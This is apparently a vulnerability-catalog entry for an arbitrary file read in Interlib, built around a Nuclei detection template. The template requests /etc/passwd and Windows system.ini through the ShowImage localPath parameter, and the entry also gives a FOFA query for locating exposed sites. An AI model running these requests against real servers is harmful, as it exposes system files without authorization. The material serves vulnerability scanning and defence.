---
title: 'interlib-fileread: Interlib - Local File Inclusion'
cve: ''
severity: 高危
type: ''
vendor: ''
product: interlib
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/interlib-fileread.yaml
biupoc_url: https://poc.biu.life/ti/pzvYuuZ2tg4zs0Mbl1FpwzB7ij7EIMZuSSz-B6SWAeyBsZgs5ryj0-Htw4DXImhpB06PkC1aL9xgjta7jVbb_tDG
references:
- https://github.com/projectdiscovery/nuclei-templates/issues/13131
- https://github.com/0xmaximus/final_freaking_nuclei_templates/blob/main/all.txt
- https://www.scribd.com/document/750003702/nykaa
- https://www.ddosi.org/one-fox-v5/
- https://github.com/projectdiscovery/nuclei-templates
---

# interlib-fileread: Interlib - Local File Inclusion

> 数据来源：[BiuPoC](https://poc.biu.life/ti/pzvYuuZ2tg4zs0Mbl1FpwzB7ij7EIMZuSSz-B6SWAeyBsZgs5ryj0-Htw4DXImhpB06PkC1aL9xgjta7jVbb_tDG) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：interlib
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Interlib has an arbitrary file read vulnerability. Attackers can use the vulnerability to read any file.

## PoC

```yaml
id: interlib-fileread

info:
  name: Interlib - Local File Inclusion
  author: pikpikcu
  severity: high
  description: |
    Interlib has an arbitrary file read vulnerability. Attackers can use the vulnerability to read any file.
  reference:
    - https://github.com/PeiQi0/PeiQi-WIKI-POC/blob/PeiQi/PeiQi_Wiki/Web%E5%BA%94%E7%94%A8%E6%BC%8F%E6%B4%9E/%E5%9B%BE%E5%88%9B%E8%BD%AF%E4%BB%B6/%E5%9B%BE%E5%88%9B%E8%BD%AF%E4%BB%B6%20%E5%9B%BE%E4%B9%A6%E9%A6%86%E7%AB%99%E7%BE%A4%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
    - https://forum.butian.net/article/217
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N
    cvss-score: 7.5
    cwe-id: CWE-22
  metadata:
    max-request: 2
    fofa-query: body="/interlib/common/"
  tags: interlib,lfi,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/interlib/report/ShowImage?localPath=etc/passwd"
      - "{{BaseURL}}/interlib/report/ShowImage?localPath=C:\\Windows\\system.ini"

    matchers-condition: and
    matchers:
      - type: regex
        regex:
          - "root:.*:0:0:"
          - "for 16-bit app support"
        condition: or

      - type: word
        part: header
        words:
          - image/jpg

      - type: status
        status:
          - 200
# digest: 4a0a0047304502200126c5d9bae0882d763982dbc05d883c888cbc2f1983e32a598386d9599c47a8022100dbfb83fa719b9b236f1ebd5b69e0f31a1404aa20f0b4e84819ff6a4fc54fafd7:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_interlib-fileread-interlib-local-file-inclusion.yaml`](../../pocs/2025/2025_interlib-fileread-interlib-local-file-inclusion.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/interlib-fileread.yaml
- https://github.com/projectdiscovery/nuclei-templates/issues/13131
- https://github.com/0xmaximus/final_freaking_nuclei_templates/blob/main/all.txt
- https://www.scribd.com/document/750003702/nykaa
- https://www.ddosi.org/one-fox-v5/
- https://github.com/projectdiscovery/nuclei-templates
